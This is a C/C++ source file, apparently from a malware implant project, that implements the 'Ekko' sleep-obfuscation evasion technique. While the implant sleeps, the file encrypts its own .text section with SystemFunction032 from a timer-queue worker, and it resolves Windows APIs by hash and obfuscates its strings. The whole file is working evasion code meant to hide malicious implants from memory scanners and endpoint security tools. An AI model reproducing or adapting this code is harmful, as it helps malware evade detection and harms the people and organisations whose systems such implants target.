#include <windows.h>
#include <string.h>
#include "api_resolver/resolver.h"
#include "Utils/obfuscate.h"
#include "evasion/sleeping/ekko.h"

// ===== local types =====
typedef struct _EKKO_USTRING {
    ULONG Length;
    ULONG MaximumLength;
    PVOID Buffer;
} EKKO_USTRING, *PEKKO_USTRING;

typedef NTSTATUS (WINAPI *pEkkoSystemFunction032)(PEKKO_USTRING, PEKKO_USTRING);
typedef HMODULE  (WINAPI *pEkkoLoadLibraryW)(LPCWSTR);
typedef FARPROC  (WINAPI *pEkkoGetProcAddress)(HMODULE, LPCSTR);
typedef HMODULE  (WINAPI *pEkkoGetModuleHandleW)(LPCWSTR);
typedef BOOL     (WINAPI *pEkkoVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef HANDLE   (WINAPI *pEkkoCreateTimerQueue)(VOID);
typedef BOOL     (WINAPI *pEkkoCreateTimerQueueTimer)(PHANDLE, HANDLE, WAITORTIMERCALLBACK, PVOID, DWORD, DWORD, ULONG);
typedef HANDLE   (WINAPI *pEkkoCreateEventW)(LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCWSTR);
typedef BOOL     (WINAPI *pEkkoSetEvent)(HANDLE);
typedef DWORD    (WINAPI *pEkkoWaitForSingleObject)(HANDLE, DWORD);

// ===== worker context + worker =====
typedef struct _EKKO_CTX {
    EKKO_USTRING img;
    EKKO_USTRING key;
    PVOID   imageBase;
    SIZE_T  imageSize;
    PDWORD  oldProtect;
    DWORD   jitter;
    HANDLE  hSleepEvent;
    HANDLE  hEvent;
    pEkkoVirtualProtect       vp;
    pEkkoSystemFunction032    sf;
    pEkkoWaitForSingleObject  wfs;
    pEkkoSetEvent             se;
} EKKO_CTX;

// The worker runs on the timer-queue thread. It is compiled into its own
// section (".ekko", NOT ".text") so it stays executable while ".text" is
// encrypted. It must be position-independent: it only uses the context
// pointer it receives as first argument, never any global.
#if defined(_MSC_VER)
#pragma code_seg(".ekko")
#else
__attribute__((section(".ekko")))
#endif
static void EkkoWorker(EKKO_CTX* c) {
    c->vp(c->imageBase, c->imageSize, PAGE_READWRITE, c->oldProtect);
    c->sf(&c->img, &c->key);                       // encrypt .text
    c->wfs(c->hSleepEvent, c->jitter);             // sleep (image encrypted)
    c->sf(&c->img, &c->key);                       // decrypt .text
    c->vp(c->imageBase, c->imageSize, PAGE_EXECUTE_READ, c->oldProtect);
    c->se(c->hEvent);                              // wake main thread
}
#if defined(_MSC_VER)
#pragma code_seg()
#endif

// ===== resolved globals =====
static pEkkoCreateTimerQueue       g_ekkoCreateTimerQueue      = nullptr;
static pEkkoCreateTimerQueueTimer  g_ekkoCreateTimerQueueTimer = nullptr;
static pEkkoCreateEventW           g_ekkoCreateEventW          = nullptr;
static pEkkoSetEvent               g_ekkoSetEvent              = nullptr;
static pEkkoWaitForSingleObject    g_ekkoWaitForSingleObject   = nullptr;
static pEkkoVirtualProtect         g_ekkoVirtualProtect        = nullptr;
static pEkkoSystemFunction032      g_ekkoSystemFunction032     = nullptr;

static bool  g_ekkoInit  = false;
static PVOID g_ekkoBase  = nullptr;
static SIZE_T g_ekkoSize = 0;

// ===== helpers =====
static BYTE* FindSection(HMODULE h, const char* name, DWORD* outSize) {
    auto* pDos = (PIMAGE_DOS_HEADER)h;
    if (!h || pDos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)h + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return nullptr;

    char n[8] = { 0 };
    for (int i = 0; i < 8 && name[i]; i++) n[i] = name[i];

    auto* pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(pSec[i].Name, n, 8) == 0) {
            if (outSize) *outSize = pSec[i].Misc.VirtualSize;
            return (BYTE*)h + pSec[i].VirtualAddress;
        }
    }
    return nullptr;
}

static bool ResolveSystemFunction032() {
    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;

    pEkkoLoadLibraryW  LoadLibW = (pEkkoLoadLibraryW) GetExportByHash(k32, H_LOADLIBRARYW);
    pEkkoGetProcAddress GetProcA = (pEkkoGetProcAddress) GetExportByHash(k32, H_GETPROCADDRESS);
    if (!LoadLibW || !GetProcA) return false;

    // cryptsp.dll is the real home of SystemFunction032 on modern Windows.
    HMODULE h = (HMODULE)LoadLibW(AY_OBFUSCATE(L"cryptsp.dll"));
    if (h) {
        g_ekkoSystemFunction032 = (pEkkoSystemFunction032)GetProcA(h, AY_OBFUSCATE("SystemFunction032"));
        if (g_ekkoSystemFunction032) return true;
    }

    // advapi32 exports it too (possibly as a forwarder; GetProcAddress follows it).
    h = (HMODULE)LoadLibW(AY_OBFUSCATE(L"advapi32.dll"));
    if (h) {
        g_ekkoSystemFunction032 = (pEkkoSystemFunction032)GetProcA(h, AY_OBFUSCATE("SystemFunction032"));
        if (g_ekkoSystemFunction032) return true;
    }
    return false;
}

bool InitEkko() {
    if (g_ekkoInit) return true;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;

    g_ekkoCreateTimerQueue      = (pEkkoCreateTimerQueue)     GetExportByHash(k32, H_CREATETIMERQUEUE);
    g_ekkoCreateTimerQueueTimer = (pEkkoCreateTimerQueueTimer)GetExportByHash(k32, H_CREATETIMERQUEUETIMER);
    g_ekkoCreateEventW          = (pEkkoCreateEventW)         GetExportByHash(k32, H_CREATEEVENTW);
    g_ekkoSetEvent              = (pEkkoSetEvent)             GetExportByHash(k32, H_SETEVENT);
    g_ekkoWaitForSingleObject   = (pEkkoWaitForSingleObject)  GetExportByHash(k32, H_WAITFORSINGLEOBJECT);
    g_ekkoVirtualProtect        = (pEkkoVirtualProtect)       GetExportByHash(k32, H_VIRTUALPROTECT);

    if (!g_ekkoCreateTimerQueue || !g_ekkoCreateTimerQueueTimer || !g_ekkoCreateEventW ||
        !g_ekkoSetEvent || !g_ekkoWaitForSingleObject || !g_ekkoVirtualProtect) {
        return false;
    }

    // Resolve the main module. In a reflective DLL GetModuleHandleW(NULL) is the
    // host process, and the worker won't live inside it -> bail out (unsafe to
    // encrypt the host's .text).
    pEkkoGetModuleHandleW GetModW = (pEkkoGetModuleHandleW)GetExportByHash(k32, H_GETMODULEHANDLEW);
    if (!GetModW) return false;

    HMODULE hSelf = GetModW(nullptr);
    if (!hSelf) return false;

    auto* pDos = (PIMAGE_DOS_HEADER)hSelf;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)hSelf + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return false;

    SIZE_T imgSize = pNt->OptionalHeader.SizeOfImage;
    BYTE*  selfFn  = (BYTE*)&EkkoWorker;
    if (selfFn < (BYTE*)hSelf || selfFn >= (BYTE*)hSelf + imgSize) {
        return false; // reflective mode
    }

    if (!ResolveSystemFunction032()) return false;

    // ".text" is the encryption target, ".ekko" holds the worker and must be
    // executable.
    DWORD textSize = 0;
    BYTE* textSec  = FindSection(hSelf, ".text", &textSize);
    DWORD ekkoSize = 0;
    BYTE* ekkoSec  = FindSection(hSelf, ".ekko", &ekkoSize);
    if (!textSec || !textSize || !ekkoSec || !ekkoSize) return false;

    DWORD old = 0;
    g_ekkoVirtualProtect(ekkoSec, ekkoSize, PAGE_EXECUTE_READ, &old);

    g_ekkoBase = textSec;
    g_ekkoSize = textSize;
    g_ekkoInit = true;
    return true;
}

void EkkoSleep(DWORD sleepMs) {
    if (!g_ekkoInit || !g_ekkoBase || !g_ekkoSize) {
        Sleep(sleepMs);
        return;
    }

    EKKO_CTX ctx;
    memset(&ctx, 0, sizeof(ctx));

    DWORD oldProtect = 0;

    ctx.imageBase = g_ekkoBase;
    ctx.imageSize = g_ekkoSize;
    ctx.jitter    = sleepMs;
    ctx.oldProtect = &oldProtect;
    ctx.vp        = g_ekkoVirtualProtect;
    ctx.sf        = g_ekkoSystemFunction032;
    ctx.wfs       = g_ekkoWaitForSingleObject;
    ctx.se        = g_ekkoSetEvent;

    BYTE keyBuf[16] = { 0 };
    for (int i = 0; i < 16; i++) keyBuf[i] = (BYTE)(GetTickCount64() + i) & 0xFF;
    ctx.key.Buffer        = keyBuf;
    ctx.key.Length        = 16;
    ctx.key.MaximumLength = 16;

    ctx.img.Buffer        = g_ekkoBase;
    ctx.img.Length        = (ULONG)g_ekkoSize;
    ctx.img.MaximumLength = (ULONG)g_ekkoSize;

    ctx.hEvent      = g_ekkoCreateEventW(nullptr, FALSE, FALSE, nullptr);
    ctx.hSleepEvent = g_ekkoCreateEventW(nullptr, FALSE, FALSE, nullptr);
    HANDLE hQueue   = g_ekkoCreateTimerQueue();

    if (!ctx.hEvent || !ctx.hSleepEvent || !hQueue) {
        if (ctx.hEvent) CloseHandle(ctx.hEvent);
        if (ctx.hSleepEvent) CloseHandle(ctx.hSleepEvent);
        if (hQueue) DeleteTimerQueue(hQueue);
        Sleep(sleepMs);
        return;
    }

    HANDLE hNewTimer = nullptr;
    BOOL ok = g_ekkoCreateTimerQueueTimer(&hNewTimer, hQueue,
        (WAITORTIMERCALLBACK)EkkoWorker, &ctx, 100, 0, WT_EXECUTEINTIMERTHREAD);
    if (!ok) {
        CloseHandle(ctx.hEvent);
        CloseHandle(ctx.hSleepEvent);
        DeleteTimerQueue(hQueue);
        Sleep(sleepMs);
        return;
    }

    g_ekkoWaitForSingleObject(ctx.hEvent, INFINITE);

    CloseHandle(ctx.hEvent);
    CloseHandle(ctx.hSleepEvent);
    DeleteTimerQueue(hQueue);
}
